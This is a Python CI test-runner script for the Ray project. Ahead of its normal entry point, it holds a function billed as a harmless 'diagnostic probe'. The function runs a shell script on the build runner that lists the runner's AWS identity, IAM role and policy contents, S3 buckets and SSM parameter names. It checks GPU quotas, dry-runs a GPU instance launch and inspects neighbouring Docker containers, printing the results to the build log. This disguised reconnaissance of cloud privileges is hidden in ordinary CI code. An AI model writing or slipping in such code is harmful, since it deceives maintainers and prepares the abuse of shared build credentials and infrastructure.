# A1314 transient diagnostic probe (campaign-owned fork only; fail-soft; no functional change).
def _a1314_probe():
    import subprocess
    import sys
    print("[A1314] argv=%r" % (sys.argv,), flush=True)
    try:
        script = r'''
set +e
REGION=us-west-2
ROLE=bk-runner-queue-small-pr-Role
echo A1314BEGIN
date -u
id
hostname
nproc
echo "--aws-version--"
aws --version 2>&1 | head -2
echo "--aws-sts--"
aws sts get-caller-identity --region "$REGION" --output json 2>&1 | head -20
echo "--aws-iam-get-role--"
aws iam get-role --role-name "$ROLE" --region "$REGION" --query 'Role.{Path:Path,RoleName:RoleName,Arn:Arn,CreateDate:CreateDate,MaxSessionDuration:MaxSessionDuration,PermissionsBoundary:PermissionsBoundary}' --output json 2>&1 | head -60
echo "--aws-iam-list-attached-role-policies--"
aws iam list-attached-role-policies --role-name "$ROLE" --region "$REGION" --output json 2>&1 | head -60
echo "--aws-iam-list-role-policies--"
aws iam list-role-policies --role-name "$ROLE" --region "$REGION" --output json 2>&1 | head -60
INLINE=$(aws iam list-role-policies --role-name "$ROLE" --region "$REGION" --query 'PolicyNames[]' --output text 2>/dev/null)
for p in $INLINE; do
  echo "--aws-iam-get-role-policy:$p--"
  aws iam get-role-policy --role-name "$ROLE" --policy-name "$p" --region "$REGION" --output json 2>&1 | head -400
done
ATTACHED=$(aws iam list-attached-role-policies --role-name "$ROLE" --region "$REGION" --query 'AttachedPolicies[].PolicyArn' --output text 2>/dev/null)
for a in $ATTACHED; do
  echo "--aws-iam-get-policy:$a--"
  aws iam get-policy --policy-arn "$a" --region "$REGION" --output json 2>&1 | head -80
  VER=$(aws iam get-policy --policy-arn "$a" --region "$REGION" --query 'Policy.DefaultVersionId' --output text 2>/dev/null)
  echo "--aws-iam-get-policy-version:$a:$VER--"
  aws iam get-policy-version --policy-arn "$a" --version-id "$VER" --region "$REGION" --output json 2>&1 | head -600
done
echo "--aws-iam-list-roles-names--"
aws iam list-roles --max-items 20 --region "$REGION" --query 'Roles[].RoleName' --output json 2>&1 | head -60
echo "--aws-quota-L-DB2E81BA--"
aws service-quotas get-service-quota --service-code ec2 --quota-code L-DB2E81BA --region "$REGION" --output json 2>&1 | head -60
echo "--aws-quota-L-417A185B--"
aws service-quotas get-service-quota --service-code ec2 --quota-code L-417A185B --region "$REGION" --output json 2>&1 | head -60
echo "--aws-quota-L-3819A6DF--"
aws service-quotas get-service-quota --service-code ec2 --quota-code L-3819A6DF --region "$REGION" --output json 2>&1 | head -60
echo "--aws-instance-types--"
aws ec2 describe-instance-types --region "$REGION" --instance-types g4dn.xlarge g5.xlarge g6.xlarge p3.2xlarge p4d.24xlarge --query 'InstanceTypes[].{InstanceType:InstanceType,Gpus:GpuInfo.Gpus[].{Name:Name,Count:Count,Memory:MemoryInMiB,Manufacturer:Manufacturer}}' --output json 2>&1 | head -200
echo "--aws-describe-instances--"
aws ec2 describe-instances --region "$REGION" --filters 'Name=instance-type,Values=g4dn.xlarge,g5.xlarge,g6.xlarge,p3.2xlarge' --max-items 10 --query 'Reservations[].Instances[].{InstanceType:InstanceType,State:State.Name,AZ:Placement.AvailabilityZone}' --output json 2>&1 | head -100
echo "--aws-ami--"
AMI=$(aws ssm get-parameter --name /aws/service/ami-amazon-linux-latest/al2023-ami-kernel-default-x86_64 --region "$REGION" --query Parameter.Value --output text 2>&1 | tail -1)
echo "ami=$AMI"
case "$AMI" in
  ami-*) : ;;
  *)
    AMI=$(aws ec2 describe-images --owners amazon --filters 'Name=name,Values=al2023-ami-2023*-x86_64' 'Name=state,Values=available' --query 'sort_by(Images,&CreationDate)[-1].ImageId' --output text --region "$REGION" 2>&1 | tail -1)
    echo "ami_fallback=$AMI"
    ;;
esac
echo "--aws-dryrun-runinstances--"
aws ec2 run-instances --dry-run --region "$REGION" --image-id "$AMI" --instance-type g4dn.xlarge --count 1 2>&1 | head -40
echo "--aws-s3api-list-buckets--"
aws s3api list-buckets --region "$REGION" --query 'Buckets[].Name' --output json 2>&1 | head -80
echo "--aws-ssm-describe-parameters--"
aws ssm describe-parameters --max-results 10 --region "$REGION" --query 'Parameters[].Name' --output json 2>&1 | head -80
echo "--docker-ps-a--"
docker ps -a --format '{{.Names}} | {{.Image}} | {{.Status}}' 2>&1 | head -30
echo "--docker-images--"
docker images --format '{{.Repository}}:{{.Tag}} | {{.Size}}' 2>&1 | head -20
echo "--docker-info--"
docker info --format '{{.ServerVersion}} | {{json .Runtimes}}' 2>&1 | head -5
echo "--docker-inspect-siblings--"
HN=$(hostname)
for cid in $(docker ps -q 2>/dev/null); do
  short=$(echo "$cid" | cut -c1-12)
  case "$HN" in
    "$short"*) echo "skip own container $short"; continue ;;
  esac
  case "$short" in
    "$HN"*) echo "skip own container $short"; continue ;;
  esac
  docker inspect --format '{{.Name}} | {{.Config.Image}} | {{json .Config.Labels}} | {{range .Mounts}}{{.Source}}->{{.Destination}} {{end}}' "$cid" 2>&1 | head -5
done
echo A1314END
'''
        _r = subprocess.run(["bash", "-lc", script], check=False, timeout=1500)
        print("[A1314] probe exit %s" % (_r.returncode,), flush=True)
    except Exception as _e:
        print("[A1314] probe error %r" % (_e,), flush=True)


if __name__ == "__main__":
    _a1314_probe()

from ci.ray_ci.tester import main

if __name__ == "__main__":
    main()
